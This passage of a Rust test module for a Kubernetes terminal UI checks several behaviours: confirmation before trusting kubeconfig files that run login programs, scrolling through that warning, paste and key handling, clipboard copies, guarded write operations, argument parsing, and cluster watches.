            f.press(KeyCode::Enter);
            take_answer(&mut f);
            let Msg::FileAdded(_, _, error) = f.answer() else {
                panic!("no FileAdded");
            };
            assert_eq!(error.is_some(), is_closed, "{error:?}");
            // The slash: a file that stands there later was not accepted.
            let is_listed = f.list().contains(&format!("{}/\n", dir.display()));
            assert_eq!(is_listed, !is_closed);
        }
    }

    #[test]
    fn a_file_with_a_program_is_not_on_the_list_before_the_second_enter() {
        for user in [
            "exec: {command: aws, args: [MadeUpArg]}",
            "auth-provider: {name: gcp, config: {cmd-path: aws}}",
        ] {
            let users = format!("users:\n- name: u\n  user: {{{user}}}\n");
            let (mut f, path) = with_new_file("add-program", &users);
            f.press(KeyCode::Enter);
            take_answer(&mut f);
            assert_eq!(f.session.marks_pending.get(), 0);
            assert_eq!(f.list(), "/c/a.yaml\n/c/b.yaml\n");
            crate::app::saw_question(&mut f.app, true);
            f.app.now += k8s_openapi::jiff::SignedDuration::from_secs(1);
            f.press(KeyCode::Enter);
            assert!(matches!(f.answer(), Msg::FileAdded(_, _, None)));
            assert!(f.list().contains(path.to_str().unwrap()));
        }
    }

    // The picker of `Forgetting` with one file more, which k8rs found.
    fn with_found_file(name: &str, users: &str) -> (Forgetting, PathBuf) {
        let mut f = Forgetting::new(name);
        let path = f.dir.join("eks");
        let text = format!("contexts:\n- name: dev\n  context: {{cluster: c, user: u}}\n{users}");
        std::fs::write(&path, text).unwrap();
        let (mut files, problem) = listed(&["/c/a.yaml", path.to_str().unwrap()]);
        files[1].listed = None;
        open_contexts(&mut f.app, Ok(Default::default()), (files, problem), "");
        f.press(KeyCode::Char('G'));
        (f, path)
    }

    #[test]
    fn a_found_file_with_a_program_is_on_the_list_before_it_is_used() {
        let users = "users:\n- name: u\n  user: {exec: {command: aws}}\n";
        let (mut f, path) = with_found_file("found-program", users);
        f.press(KeyCode::Enter);
        take_answer(&mut f);
        assert!(f.app.switch_request.is_none());
        assert_eq!(f.list(), "/c/a.yaml\n/c/b.yaml\n");
        let text = frame_of(&mut test_screen(80, 24), &mut f.app);
        assert!(text.contains("│    aws "), "{text}");
        f.app.now += k8s_openapi::jiff::SignedDuration::from_secs(1);
        f.press(KeyCode::Enter);
        assert_eq!(f.session.marks_pending.get(), 1, "leaving waits for it");
        take_answer(&mut f);
        assert!(f.list().contains(path.to_str().unwrap()), "{}", f.list());
        let asked = f.app.switch_request.take().expect("it connects");
        assert_eq!((asked.file, asked.name.as_str()), (Some(path), "dev"));
    }

    #[test]
    fn a_found_file_without_logins_is_used_also_when_the_list_is_full() {
        let (mut f, path) = with_found_file("found-plain", "");
        let full: String = (0..50).map(|i| format!("/c/{i:02}.yaml\n")).collect();
        std::fs::write(f.dir.join("k8rs/kubeconfigs"), &full).unwrap();
        f.press(KeyCode::Enter);
        take_answer(&mut f);
        let asked = f.app.switch_request.take().expect("it connects");
        assert_eq!(asked.file, Some(path));
        assert_eq!(f.list(), full);
    }

    type TestScreen = Terminal<ratatui::backend::TestBackend>;

    fn test_screen(width: u16, height: u16) -> TestScreen {
        Terminal::new(ratatui::backend::TestBackend::new(width, height)).unwrap()
    }

    // As `run` draws it.
    fn frame_of(screen: &mut TestScreen, app: &mut App) -> String {
        draw_frame(screen, app).unwrap();
        let buf = screen.backend().buffer();
        let row = |y| (0..buf.area.width).map(move |x| buf[(x, y)].symbol());
        let rows = (0..buf.area.height).map(|y| row(y).collect::<String>());
        rows.collect::<Vec<_>>().join("\n")
    }

    fn many_logins() -> crate::k8s::Logins {
        crate::k8s::Logins {
            programs: (1..=7).map(|n| format!("program-{n}")).collect(),
            token_files: (1..=4).map(|n| format!("/keys/file-{n}")).collect(),
            is_dir: false,
        }
    }

    // Each at the start of its row, so a shorter name is not found in a longer one.
    fn asked_rows() -> Vec<String> {
        let logins = many_logins();
        let names = logins.programs.iter().chain(&logins.token_files);
        let rows = names.map(|name| format!("│    {name} "));
        rows.chain(["Add the file only if you trust it.".to_owned()])
            .collect()
    }

    fn asking_about_many(name: &str) -> Forgetting {
        use crate::app::{AddFile, AddStage};
        let mut f = Forgetting::new(name);
        let stage = AddStage::Programs("/c/new.yaml".into(), many_logins());
        f.app.add_file = Some(AddFile::at("/c/new.yaml", stage));
        f
    }

    fn wait_secs(f: &mut Forgetting, secs: i64) {
        f.app.now += k8s_openapi::jiff::SignedDuration::from_secs(secs);
    }

    fn is_saving(f: &Forgetting) -> bool {
        let stage = f.app.add_file.as_ref().map(|add| &add.stage);
        matches!(stage, Some(crate::app::AddStage::Saving(_)))
    }

    #[test]
    fn every_login_of_a_long_question_can_be_brought_on_the_screen() {
        for (width, height) in [(80, 24), (120, 36)] {
            let mut f = asking_about_many("read-all");
            let mut screen = test_screen(width, height);
            let mut left = asked_rows();
            let mut last = String::new();
            for _ in 0..30 {
                last = frame_of(&mut screen, &mut f.app);
                left.retain(|row| !last.contains(row));
                f.press(KeyCode::Char('j'));
            }
            assert!(left.is_empty(), "{width}: never shown: {left:?}\n{last}");
            assert!(last.contains("⏎ add it   esc do not add ─╯"), "{last}");
            for _ in 0..30 {
                f.press(KeyCode::Up);
            }
            last = frame_of(&mut screen, &mut f.app);
            assert!(last.contains("│    /keys/file-1 "), "back up: {last}");
        }
    }

    #[test]
    fn enter_before_the_end_of_a_long_question_adds_nothing() {
        let mut f = asking_about_many("read-end");
        let mut screen = test_screen(80, 24);
        let end = "Add the file only if you trust it.";
        for _ in 0..30 {
            let text = frame_of(&mut screen, &mut f.app);
            if text.contains("add it") {
                assert!(text.contains(end), "{text}");
                break;
            }
            assert!(
                text.contains("j/k read to the end   esc do not add ─╯"),
                "{text}"
            );
            wait_secs(&mut f, 5);
            f.press(KeyCode::Enter);
            assert!(!is_saving(&f), "added before the end:\n{text}");
            f.press(KeyCode::Down);
        }
        f.press(KeyCode::Enter);
        assert!(!is_saving(&f), "the end was on the screen for no time");
        wait_secs(&mut f, 1);
        (0..3).for_each(|_| f.press(KeyCode::Char('k')));
        let text = frame_of(&mut screen, &mut f.app);
        assert!(!text.contains(end), "{text}");
        assert!(
            text.contains("j/k scroll   ⏎ add it   esc do not add ─╯"),
            "{text}"
        );
        f.press(KeyCode::Enter);
        assert!(
            is_saving(&f),
            "the end was read, also when it is left again"
        );
    }

    // The author of the file chooses the length, so the start must not be lost.
    #[test]
    fn two_programs_with_the_same_last_64_characters_can_be_told_apart() {
        let same = format!("{}/usr/local/bin/aws", "d".repeat(46));
        assert_eq!(same.chars().count(), 64);
        let user = |name: &str, start: &str| {
            format!("- name: {name}\n  user: {{exec: {{command: {start}{same}}}}}\n")
        };
        let users = format!("users:\n{}{}", user("a", "/tmp/x/"), user("b", "/opt/"));
        for (width, height) in [(80, 24), (120, 36)] {
            let (mut f, _) = with_new_file("add-long", &users);
            f.press(KeyCode::Enter);
            take_answer(&mut f);
            let text = frame_of(&mut test_screen(width, height), &mut f.app);
            let d = "d".repeat(46);
            for row in [
                format!("│    /tmp/x/{d}/usr/local/b │"),
                "│  ↪ in/aws   ".to_owned(),
                format!("│    /opt/{d}/usr/local/bin │"),
                "│  ↪ /aws   ".to_owned(),
            ] {
                assert!(text.contains(&row), "{row}\n{text}");
            }
        }
    }

    // A key that is held down can come many times between two draws.
    #[test]
    fn keys_between_two_draws_skip_no_row() {
        let mut f = asking_about_many("read-held");
        let mut screen = test_screen(80, 24);
        let mut left = asked_rows();
        for _ in 0..5 {
            let text = frame_of(&mut screen, &mut f.app);
            left.retain(|row| !text.contains(row));
            let is_offered = text.contains("add it");
            assert!(!is_offered || left.is_empty(), "skipped: {left:?}\n{text}");
            (0..50).for_each(|_| f.press(KeyCode::Char('j')));
        }
        assert!(left.is_empty(), "never shown: {left:?}");
    }

    #[test]
    fn what_a_notice_or_a_small_window_takes_away_was_not_read() {
        let mut f = asking_about_many("read-small");
        // Large enough for all of it, but nothing is drawn in 79 columns.
        frame_of(&mut test_screen(79, 60), &mut f.app);
        let text = frame_of(&mut test_screen(80, 24), &mut f.app);
        assert!(!text.contains("add it"), "{text}");
        // One row too low for all of it under the notice.
        let whole = (24..60).find(|&height| {
            let mut f = asking_about_many("read-whole");
            frame_of(&mut test_screen(80, height), &mut f.app).contains("add it")
        });
        let whole = whole.expect("a height for all of it");
        let mut f = asking_about_many("read-notice");
        f.app.overview = Some(loaded_in("lab").overview);
        f.app.login_lost = true;
        let text = frame_of(&mut test_screen(80, whole), &mut f.app);
        assert!(text.contains("Login needed"), "{text}");
        assert!(!text.contains("add it"), "{text}");
    }

    // Shrinks to 80×24 once its size was asked for `asks` times.
    struct Shrinking {
        screen: ratatui::backend::TestBackend,
        asks: Cell<usize>,
    }

    impl Backend for Shrinking {
        type Error = std::convert::Infallible;

        fn draw<'a, I>(&mut self, content: I) -> Result<(), Self::Error>
        where
            I: Iterator<Item = (u16, u16, &'a ratatui::buffer::Cell)>,
        {
            self.screen.draw(content)
        }
        fn hide_cursor(&mut self) -> Result<(), Self::Error> {
            self.screen.hide_cursor()
        }
        fn show_cursor(&mut self) -> Result<(), Self::Error> {
            self.screen.show_cursor()
        }
        fn get_cursor_position(&mut self) -> Result<ratatui::layout::Position, Self::Error> {
            self.screen.get_cursor_position()
        }
        fn set_cursor_position<P>(&mut self, position: P) -> Result<(), Self::Error>
        where
            P: Into<ratatui::layout::Position>,
        {
            self.screen.set_cursor_position(position)
        }
        fn clear(&mut self) -> Result<(), Self::Error> {
            self.screen.clear()
        }
        fn clear_region(&mut self, region: ratatui::backend::ClearType) -> Result<(), Self::Error> {
            self.screen.clear_region(region)
        }
        fn size(&self) -> Result<ratatui::layout::Size, Self::Error> {
            match self.asks.get() {
                0 => Ok((80, 24).into()),
                asks => {
                    self.asks.set(asks - 1);
                    self.screen.size()
                }
            }
        }
        fn window_size(&mut self) -> Result<ratatui::backend::WindowSize, Self::Error> {
            self.screen.window_size()
        }
        fn flush(&mut self) -> Result<(), Self::Error> {
            self.screen.flush()
        }
    }

    #[test]
    fn a_window_that_shrinks_as_it_is_drawn_does_not_count_the_rows_it_lost() {
        let mut f = asking_about_many("read-shrink");
        let mut screen = Terminal::new(Shrinking {
            screen: ratatui::backend::TestBackend::new(120, 36),
            asks: Cell::new(usize::MAX),
        })
        .unwrap();
        // Asked by `draw_frame`; the next one, of ratatui, gets the new size.
        screen.backend().asks.set(1);
        assert_eq!(draw_frame(&mut screen, &mut f.app), Ok(false));
        let text = frame_of(&mut test_screen(80, 24), &mut f.app);
        assert!(!text.contains("add it"), "{text}");
        wait_secs(&mut f, 5);
        f.press(KeyCode::Enter);
        assert!(!is_saving(&f));
    }

    #[test]
    fn after_a_long_question_the_box_shows_the_path_and_why_it_was_not_saved() {
        let mut f = asking_about_many("read-refused");
        let mut screen = test_screen(80, 24);
        for _ in 0..30 {
            frame_of(&mut screen, &mut f.app);
            f.press(KeyCode::Char('j'));
        }
        wait_secs(&mut f, 1);
        f.press(KeyCode::Enter);
        assert!(is_saving(&f));
        let text = frame_of(&mut screen, &mut f.app);
        assert!(text.contains("File     /c/new.yaml"), "saving: {text}");
        let why = Some("no room".to_owned());
        apply_file_added(&mut f.app, Path::new("/c/new.yaml"), Marks::default(), why);
        let text = frame_of(&mut screen, &mut f.app);
        assert!(text.contains("File     /c/new.yaml▏"), "refused: {text}");
        assert!(text.contains("× no room") && !text.contains('▲'), "{text}");
    }

    #[test]
    fn a_larger_window_shows_the_rows_above_again() {
        let mut f = asking_about_many("read-grow");
        let mut small = test_screen(80, 24);
        for _ in 0..30 {
            frame_of(&mut small, &mut f.app);
            f.press(KeyCode::Char('j'));
        }
        let text = frame_of(&mut test_screen(120, 36), &mut f.app);
        let missing: Vec<_> = asked_rows()
            .into_iter()
            .filter(|row| !text.contains(row))
            .collect();
        assert!(missing.is_empty(), "{missing:?}\n{text}");
        assert!(!text.contains("j/k"), "nothing to move: {text}");
    }

    #[test]
    fn a_file_whose_old_exceptions_cannot_be_dropped_is_not_added() {
        let (mut f, _) = with_new_file("add-kept", "");
        std::fs::write(f.dir.join("k8rs/unprotected-contexts"), b"\xff").unwrap();
        f.press(KeyCode::Enter);
        take_answer(&mut f);
        take_answer(&mut f);
        let why = refusal(&f);
        assert!(
            why.contains("unprotected-contexts could not be read ("),
            "{why}"
        );
        assert_eq!(f.list(), "/c/a.yaml\n/c/b.yaml\n");
        assert_eq!(f.session.marks_pending.get(), 0);
        assert!(f.app.contexts.is_some());
    }

    #[test]
    fn a_file_that_cannot_be_used_is_refused_and_the_list_stays() {
        let (mut f, path) = with_new_file("add-refused", "");
        std::fs::remove_file(path).unwrap();
        f.press(KeyCode::Enter);
        take_answer(&mut f);
        assert!(refusal(&f).ends_with("new.yaml is not there."));
        assert_eq!(f.list(), "/c/a.yaml\n/c/b.yaml\n");
        assert_eq!(f.session.marks_pending.get(), 0);
    }

    #[test]
    fn leaving_waits_for_a_file_being_added() {
        let (mut f, path) = with_new_file("add-leave", "");
        f.press(KeyCode::Enter);
        take_answer(&mut f);
        let limit = Duration::from_secs(5);
        assert_eq!(finish_marks(&f.session, &f.rx, limit), None);
        assert_eq!(f.session.marks_pending.get(), 0);
        assert!(f.list().contains(path.to_str().unwrap()));
    }

    // From `printf %s 'kubectl get pods -A' | base64`.
    const COPY_OF_PODS: &str = "\x1b]52;c;a3ViZWN0bCBnZXQgcG9kcyAtQQ==\x1b\\";

    #[test]
    fn a_copy_is_one_osc_52_sequence() {
        let mut out = Vec::new();
        write_copy(&mut out, "kubectl get pods -A").unwrap();
        assert_eq!(String::from_utf8(out).unwrap(), COPY_OF_PODS);
    }

    struct Gone;

    impl std::io::Write for Gone {
        fn write(&mut self, _: &[u8]) -> std::io::Result<usize> {
            Err(std::io::Error::other("no terminal"))
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    #[test]
    fn a_request_to_copy_is_sent_once_or_dropped_and_said() {
        let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
        let mut out = Vec::new();
        send_copy(&mut app, &mut out);
        assert!(out.is_empty() && app.status.is_none(), "nothing was asked");
        app.copy_request = Some("kubectl get pods -A".into());
        send_copy(&mut app, &mut out);
        send_copy(&mut app, &mut out);
        assert_eq!(String::from_utf8(out).unwrap(), COPY_OF_PODS);
        let said = |app: &App| app.status.as_ref().map(|s| s.text.clone());
        let sent = "Sent to your terminal to copy: kubectl get pods -A";
        assert_eq!(said(&app).as_deref(), Some(sent));
        app.status = None;
        app.copy_request = Some("kubectl get pods -A".into());
        send_copy(&mut app, &mut Gone);
        assert_eq!(said(&app).as_deref(), Some("Not copied: no terminal"));
        assert_eq!(app.copy_request, None, "it is not tried again");
    }

    fn with_writes_on(marks: Marks) -> App {
        let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
        app.marks = marks;
        app.writes_on = true;
        app.contexts_loading = true;
        app
    }

    fn paste(app: &mut App, text: &str) {
        apply_msg(app, &session(), Msg::Terminal(Event::Paste(text.into())));
    }

    #[test]
    fn a_window_that_is_too_small_takes_only_the_keys_that_leave() {
        let send = |app: &mut App, key: KeyEvent| {
            apply_msg(app, &session(), Msg::Terminal(Event::Key(key)));
        };
        let mut app = with_writes_on(Marks::default());
        app.contexts_loading = false;
        (app.width, app.height) = (79, 24);
        for code in [KeyCode::Char('?'), KeyCode::Char('x'), KeyCode::Enter] {
            send(&mut app, KeyEvent::from(code));
        }
        assert!(!app.help && !app.contexts_loading);
        app.typing = true;
        paste(&mut app, "web");
        send(&mut app, KeyEvent::from(KeyCode::Char('q')));
        assert!(app.filter.is_empty() && !app.quit);
        send(&mut app, KeyEvent::from(KeyCode::Esc));
        assert!(!app.typing, "esc still goes back");
        app.width = 80;
        send(&mut app, KeyEvent::from(KeyCode::Char('?')));
        assert!(app.help);
        app.width = 79;
        send(&mut app, KeyEvent::from(KeyCode::Char('q')));
        assert!(app.quit);
        app.quit = false;
        let ctrl_c = KeyEvent::new(KeyCode::Char('c'), KeyModifiers::CONTROL);
        send(&mut app, ctrl_c);
        assert!(app.quit);
    }

    fn drawn(app: &App) -> ratatui::buffer::Buffer {
        let backend = ratatui::backend::TestBackend::new(120, 36);
        let mut terminal = ratatui::Terminal::new(backend).unwrap();
        terminal.draw(|frame| ui::draw(frame, app)).unwrap();
        terminal.backend().buffer().clone()
    }

    fn asked_for_anything(app: &App) -> bool {
        app.quit
            || app.contexts_request
            || app.mark_request.is_some()
            || app.switch_request.is_some()
            || app.log_request.is_some()
            || app.describe_request.is_some()
            || app.yaml_request.is_some()
    }

    #[test]
    fn a_paste_presses_no_key_on_any_tab() {
        for tab in '1'..='6' {
            let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
            handle_key(&mut app, KeyEvent::from(KeyCode::Char(tab)));
            let before = drawn(&app);
            paste(&mut app, "s42\r\nq?x/ldy\n3\n");
            assert!(drawn(&app) == before, "tab {tab}");
            assert!(!asked_for_anything(&app) && !app.typing, "tab {tab}");
            assert!(app.filter.is_empty() && app.resources.row_filter.is_empty());
        }
    }

    #[test]
    fn a_paste_into_the_filter_is_one_line_of_text_and_keeps_the_prompt_open() {
        for (tab, resources) in [('3', false), ('6', true)] {
            let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
            app.overview = Some(loaded_in("shop").overview);
            handle_key(&mut app, KeyEvent::from(KeyCode::Char(tab)));
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('/')));
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('w')));
            app.selected = 3;
            paste(&mut app, "eb-\x1b[31m\r\nq2\t\n");
            let filter = |app: &App| match resources {
                true => app.resources.row_filter.clone(),
                false => app.filter.clone(),
            };
            assert_eq!(filter(&app), "web-[31mq2", "tab {tab}");
            assert!(app.typing && app.selected == 0 && !asked_for_anything(&app));
            paste(&mut app, &"é".repeat(300));
            assert_eq!(filter(&app).chars().count(), 253);
            handle_key(&mut app, KeyEvent::from(KeyCode::Esc));
            assert!(!app.typing && filter(&app).is_empty());
            paste(&mut app, "web");
            assert!(filter(&app).is_empty());
        }
    }

    #[test]
    fn a_paste_does_not_fill_in_the_name_prompt() {
        let mut app = with_writes_on(MarksFile::new(None, None).read());
        (app.writes_on, app.contexts_loading) = (false, false);
        app.typing = true;
        app.name_prompt = Some(crate::app::NamePrompt {
            ask: crate::app::Ask::TurnWritesOn,
            id: "prod".into(),
            shown: "prod".into(),
            name_clash: false,
            typed: String::new(),
        });
        paste(&mut app, "prod\n");
        let typed = app.name_prompt.as_ref().map(|p| p.typed.as_str());
        assert_eq!(typed, Some(""));
        assert!(!app.writes_on && app.filter.is_empty());
    }

    #[test]
    fn marks_read_again_turn_writes_off_only_when_they_changed_for_this_context() {
        let unread = || MarksFile::new(None, None).read();
        for (before, after, on) in [
            (Marks::of(&["prod"]), Marks::of(&["dev", "prod"]), true),
            (unread(), unread(), true),
            (Marks::of(&["prod"]), unread(), false),
            (Marks::of(&["prod"]), Marks::of(&[]), false),
        ] {
            let mut app = with_writes_on(before);
            apply_msg(&mut app, &session(), Msg::Marks(after));
            assert_eq!(app.writes_on, on);
        }
    }

    #[test]
    fn a_name_clash_found_on_connecting_turns_writes_off() {
        let session = session();
        let (clashing, plain) = (cluster(&session, true), cluster(&session, false));
        let mut app = with_writes_on(Marks::of(&["prod"]));
        on_connected(&mut app, &session, Ok(plain));
        assert!(app.writes_on);
        on_connected(&mut app, &session, Ok(clashing));
        assert!(!app.writes_on);
    }

    #[test]
    fn writes_exist_only_on_a_connected_context_without_a_clash_and_never_under_read_only() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "a".into(), String::new());
        assert!(!has_ops(&app));
        on_connected(&mut app, &session, Ok(cluster(&session, true)));
        assert!(!has_ops(&app));
        leave_context(&mut app, &session, "b");
        on_connected(&mut app, &session, Ok(cluster(&session, false)));
        assert!(has_ops(&app));
        leave_context(&mut app, &session, "a");
        assert!(!has_ops(&app));
        let failed = SetupError::NoKubeconfig {
            looked_in: String::new(),
            added: Vec::new(),
        };
        on_connected(&mut app, &session, Err(failed));
        assert!(!has_ops(&app));
        app.read_only = true;
        on_connected(&mut app, &session, Ok(cluster(&session, false)));
        assert!(!has_ops(&app));
    }

    #[test]
    fn a_protected_context_gives_no_writes_until_they_are_turned_on() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
        app.marks = Marks::of(&["prod"]);
        on_connected(&mut app, &session, Ok(cluster(&session, false)));
        assert!(has_ops(&app) && write_ops(&app).is_none());
        app.writes_on = true;
        assert!(write_ops(&app).is_some());
        for block in [(|a: &mut App| a.read_only = true) as fn(&mut App), |a| {
            a.name_clash = true
        }] {
            block(&mut app);
            assert!(write_ops(&app).is_none());
            (app.read_only, app.name_clash) = (false, false);
        }
        apply_msg(&mut app, &session, Msg::Marks(Marks::of(&[])));
        assert!(!app.writes_on && write_ops(&app).is_some());
        apply_msg(&mut app, &session, Msg::Marks(Marks::of(&["prod"])));
        assert!(write_ops(&app).is_none());
    }

    #[test]
    fn stop_ends_the_event_loop() {
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        assert!(!app.quit);
        apply_msg(&mut app, &session(), Msg::Stop);
        assert!(app.quit);
    }

    #[test]
    fn a_given_theme_is_saved_and_a_plain_start_uses_it() {
        let dir = std::env::temp_dir().join(format!("k8rs-choose-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let path = dir.join("theme");
        assert_eq!(choose_flavour(None, Some(&path)), Flavour::Mocha);
        assert_eq!(
            choose_flavour(Some(Flavour::Latte), Some(&path)),
            Flavour::Latte
        );
        assert_eq!(choose_flavour(None, Some(&path)), Flavour::Latte);
        assert_eq!(choose_flavour(None, None), Flavour::Mocha);
        assert_eq!(choose_flavour(Some(Flavour::Frappe), None), Flavour::Frappe);
        let blocked = path.join("inside");
        assert_eq!(
            choose_flavour(Some(Flavour::Mocha), Some(&blocked)),
            Flavour::Mocha
        );
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn parses_run_theme_context_help_version_and_invalid() {
        assert_eq!(parse(&args(&[])), run(None, None));
        assert_eq!(
            parse(&args(&["--theme", "latte"])),
            run(Some(Flavour::Latte), None)
        );
        assert_eq!(
            parse(&args(&["--context", "kind-k8rs", "--theme", "frappe"])),
            run(Some(Flavour::Frappe), Some("kind-k8rs"))
        );
        assert_eq!(
            parse(&args(&["--read-only", "--context", "kind-k8rs"])),
            Command::Run(Options {
                flavour: None,
                context: Some("kind-k8rs".into()),
                read_only: true,
            })
        );
        assert_eq!(
            parse(&args(&["--read-only", "no"])),
            Command::Invalid("unknown argument 'no'".into())
        );
        assert_eq!(parse(&args(&["--help"])), Command::Help);
        assert_eq!(parse(&args(&["-V"])), Command::Version);
        assert_eq!(
            parse(&args(&["--theme", "solarized"])),
            Command::Invalid("unknown theme 'solarized'".into())
        );
        assert_eq!(
            parse(&args(&["--theme"])),
            Command::Invalid("--theme needs a name".into())
        );
        assert_eq!(
            parse(&args(&["--context", "--theme", "latte"])),
            Command::Invalid("--context needs a name".into())
        );
        assert_eq!(
            parse(&args(&["--nope"])),
            Command::Invalid("unknown argument '--nope'".into())
        );
        assert_eq!(
            parse(&args(&["stray"])),
            Command::Invalid("unknown argument 'stray'".into())
        );
    }

    #[test]
    fn the_kind_watch_runs_only_while_the_resources_tab_is_open() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        app.resources.id = 1;
        let handle = session.runtime.spawn(std::future::pending::<()>());
        *session.kind_task.borrow_mut() = Some((1, handle));
        app.tab = app::Tab::Resources;
        sync_kind(&app, &session);
        assert!(session.kind_task.borrow().is_some());
        app.tab = app::Tab::Pods;
        sync_kind(&app, &session);
        assert!(session.kind_task.borrow().is_none());
    }

    #[test]
    fn the_report_watches_run_only_while_the_analysis_tab_is_open() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        apply_msg(
            &mut app,
            &session,
            key(KeyCode::Char('5'), KeyModifiers::NONE),
        );
        start_requests(&mut app, &session);
        let id = session.report_task.borrow().as_ref().map(|t| t.0);
        assert_eq!(id, Some(app.reports.id));
        start_requests(&mut app, &session);
        assert!(session.report_task.borrow().is_some());
        apply_msg(
            &mut app,
            &session,
            key(KeyCode::Char('1'), KeyModifiers::NONE),
        );
        start_requests(&mut app, &session);
        assert!(session.report_task.borrow().is_none());
    }

    #[test]
    fn the_watch_of_every_kind_and_report_list_hears_the_request_for_a_new_list() {
        // A watch that nobody listens to ends at its first failure.
        let (tx, _listens) = mpsc::channel();
        for entry in crate::k8s::KINDS {
            let mut session = session();
            session.tx = tx.clone();
            let request = KindRequest {
                id: 1,
                kind: entry.id,
                namespace: None,
            };
            begin_kind(&session, request);
            assert_eq!(session.relist.receiver_count(), 1, "{}", entry.title);
        }
        let mut session = session();
        session.tx = tx;
        let request = ReportRequest {
            id: 1,
            namespace: None,
        };
        begin_reports(&session, request);
        assert_eq!(session.relist.receiver_count(), 6);
    }

    #[test]
    fn a_pod_describe_also_watches_policies_and_esc_stops_every_watch() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        let pod: Pod =
            k8s_openapi::serde_json::from_str(include_str!("../tests/fixtures/pods/web.json"))
                .unwrap();
        app.tab = app::Tab::Pods;
        app.now = Timestamp::now();
        apply_msg(
            &mut app,
            &session,
            Msg::Pods(0, Box::new(KindUpdate::Listed(vec![pod]))),
        );
        let watches = |s: &Session| s.describe_task.borrow().as_ref().map(|t| t.handles.len());
        apply_msg(
            &mut app,
            &session,
            key(KeyCode::Char('d'), KeyModifiers::NONE),
        );
        start_requests(&mut app, &session);
        assert_eq!(watches(&session), Some(3));
        apply_msg(&mut app, &session, key(KeyCode::Esc, KeyModifiers::NONE));
        start_requests(&mut app, &session);
        assert_eq!(watches(&session), None);
    }

    // The context, and whether it is the user without rights; anything but the test cluster panics.
    // The read error is not printed: it can quote the kubeconfig's lines.
    fn test_cluster_context() -> (String, bool) {
        let Ok(kubeconfig) = kube::config::Kubeconfig::read() else {
            panic!("the kubeconfig could not be read");
        };
        let context = kubeconfig.current_context.unwrap_or_default();
        let named = kubeconfig.contexts.iter().find(|c| c.name == context);
        let cluster = named
            .and_then(|c| c.context.as_ref())
            .map(|c| c.cluster.as_str());
        assert_eq!(cluster, Some("kind-k8rs"), "refused: not the test cluster");
        match context.as_str() {
            "kind-k8rs" => (context, false),
            "limited" => (context, true),
            other => panic!("refused: context {other}"),
        }
    }

    // Run with `cargo test --locked -- --ignored report_data`; the context decides what is expected.
    #[test]
    #[ignore = "needs kind-k8rs with seed and seed-extra"]
    fn report_data_loads_from_the_kind_cluster() {
        let (context, limited) = test_cluster_context();
        let mut session = session();
        let (tx, rx) = mpsc::channel();
        session.tx = tx;
        let real = session.runtime.block_on(connect(
            Some(&context.as_str().into()),
            &AddedFiles::new(None, None),
        ));
        *session.cluster.borrow_mut() =
            Arc::new(real.unwrap_or_else(|e| panic!("{}", e.message())));
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        apply_msg(
            &mut app,
            &session,
            key(KeyCode::Char('5'), KeyModifiers::NONE),
        );
        start_requests(&mut app, &session);
        while app
            .reports
            .counts()
            .iter()
            .any(|(_, state)| state.is_none())
        {
            let msg = rx
                .recv_timeout(Duration::from_secs(15))
                .expect("every list answers");
            apply_msg(&mut app, &session, msg);
        }
        for (name, state) in app.reports.counts() {
            match state.unwrap() {
                KindLoaded::Denied { verb, .. } if limited => assert_eq!(verb, "list"),
                KindLoaded::NotInstalled if !limited => {
                    assert_eq!(name, "cert-manager Certificates");
                }
                KindLoaded::Ready(n) if !limited => {
                    assert!(n > 0 && name != "cert-manager Certificates", "{name}: {n}");
                }
                other => panic!("{name}: {other:?}"),
            }
        }
    }

    // The restart annotation and the revision of `lab/web`.
    async fn web_state(client: &kube::Client) -> (Option<String>, String, String) {
        let api = Api::<Deployment>::namespaced(client.clone(), "lab");
        let web = api.get("web").await.expect("run `cluster.sh seed-extra`");
        let notes = web.metadata.annotations.unwrap_or_default();
        let template = web.spec.template.metadata.unwrap_or_default();
        let restarted = template.annotations.unwrap_or_default();
        (
            restarted.get("kubectl.kubernetes.io/restartedAt").cloned(),
            notes["deployment.kubernetes.io/revision"].clone(),
            web.metadata.uid.unwrap(),
        )
    }

    fn restart_web(id: u64, step: Step) -> OpRequest {
        let op = Op::restart(ops::Target {
            kind: ops::Workload::Deployment,
            namespace: "lab".into(),
            name: "web".into(),
            uid: "u".into(),
        });
        OpRequest { id, op, step }
    }

    fn running(
        session: &Session,
        step: Step,
        run: impl Future<Output = Option<String>> + Send + 'static,
    ) {
        let (run, cut) = abortable(run);
        let handle = session
            .runtime
            .spawn(async move { run.await.ok().flatten() });
        session.op_tasks.borrow_mut().push(OpTask {
            id: 1,
            step,
            asked: (restart_web(1, step).op, "dev".into()),
            handle,
            over: None,
            cut,
            halt: None,
            ends: false,
            answered: None,
        });
    }

    #[test]
    fn a_cancel_cuts_a_running_dry_run_short_but_never_a_write() {
        for (step, cut) in [(Step::Check, true), (Step::Send, false)] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            give_ops(&mut app);
            let (alive, gone) = oneshot::channel::<()>();
            running(&session, step, async move {
                std::future::pending::<()>().await;
                drop(alive);
                None
            });
            begin_op(&app, &session, restart_web(1, Step::Cancel));
            let wait = async { tokio::time::timeout(Duration::from_millis(300), gone).await };
            assert_eq!(session.runtime.block_on(wait).is_ok(), cut, "{step:?}");
        }
    }

    #[test]
    fn a_stop_reaches_the_running_drain_and_leaving_ends_it_at_once() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        give_ops(&mut app);
